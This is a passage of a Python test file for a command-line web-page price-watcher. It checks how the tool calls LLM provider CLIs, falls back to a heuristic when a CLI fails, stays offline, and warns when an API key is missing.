                    "<p>Price drop: Pro is now 50% off</p></main></body></html>", encoding="utf-8")

    rec = spawn(monkeypatch, stdout="thinking…\n" + json.dumps(VERDICT))
    monkeypatch.setattr(shutil, "which", lambda b, *a, **k: f"/usr/bin/{b}")
    result = runner.invoke(app, ["--db", db, "run", wid, "--provider", "claude-cli", "--json"],
                           catch_exceptions=False)
    assert result.exit_code == 0, result.output
    [outcome] = json.loads(result.stdout)
    assert outcome["status"] == "alerted"
    assert outcome["report"]["mode"] == "llm" and outcome["report"]["title"] == VERDICT["title"]
    assert rec.argv == ["claude", "-p", "--output-format", "text"]

    # Global flag form + a failing CLI → graceful heuristic fallback, still alerts.
    page.write_text("<html><body><main><h1>Acme pricing</h1><h2>Pro</h2><p>$29/mo</p>"
                    "<p>Price drop again</p></main></body></html>", encoding="utf-8")
    failing = spawn(monkeypatch, returncode=1, stderr="not logged in")
    result = runner.invoke(app, ["--db", db, "--provider", "codex-cli", "run", wid, "--json"],
                           catch_exceptions=False)
    [outcome] = json.loads(result.stdout)
    assert outcome["status"] == "alerted" and outcome["report"]["mode"] == "heuristic"
    assert failing.argv[0] == "codex"


def test_offline_run_never_spawns_even_with_clis_installed(
    db: str, tmp_path: Path, which_all: list[str], no_subprocess: None,
) -> None:
    page = tmp_path / "p.html"
    page.write_text("<html><body><p>$10</p></body></html>", encoding="utf-8")
    added = runner.invoke(app, ["--db", db, "add", f"Watch {page.as_uri()} for price changes", "--json"],
                          catch_exceptions=False)
    assert added.exit_code == 0, added.output
    assert runner.invoke(app, ["--db", db, "run"], catch_exceptions=False).exit_code == 0
    page.write_text("<html><body><p>$5</p><p>Price drop</p></body></html>", encoding="utf-8")
    result = runner.invoke(app, ["--db", db, "run", "--json"], catch_exceptions=False)
    assert result.exit_code == 0 and json.loads(result.stdout)[0]["status"] in ("alerted", "suppressed")


def test_add_with_provider_falls_back_when_cli_fails(db: str, monkeypatch: pytest.MonkeyPatch) -> None:
    rec = spawn(monkeypatch, returncode=1, stderr="boom")
    monkeypatch.setattr(shutil, "which", lambda b, *a, **k: f"/usr/bin/{b}")
    result = runner.invoke(app, ["--db", db, "add", "Watch https://example.com/pricing for price drops",
                                 "--provider", "qwen-cli", "--json"], catch_exceptions=False)
    assert result.exit_code == 0, result.output
    assert json.loads(result.stdout)["urls"] == ["https://example.com/pricing"]
    assert rec.argv[:2] == ["qwen", "-p"]


def test_run_warns_when_explicit_preset_has_no_key(db: str) -> None:
    result = runner.invoke(app, ["--db", db, "--provider", "deepseek", "run"])
    assert "DEEPSEEK_API_KEY is not set" in result.output
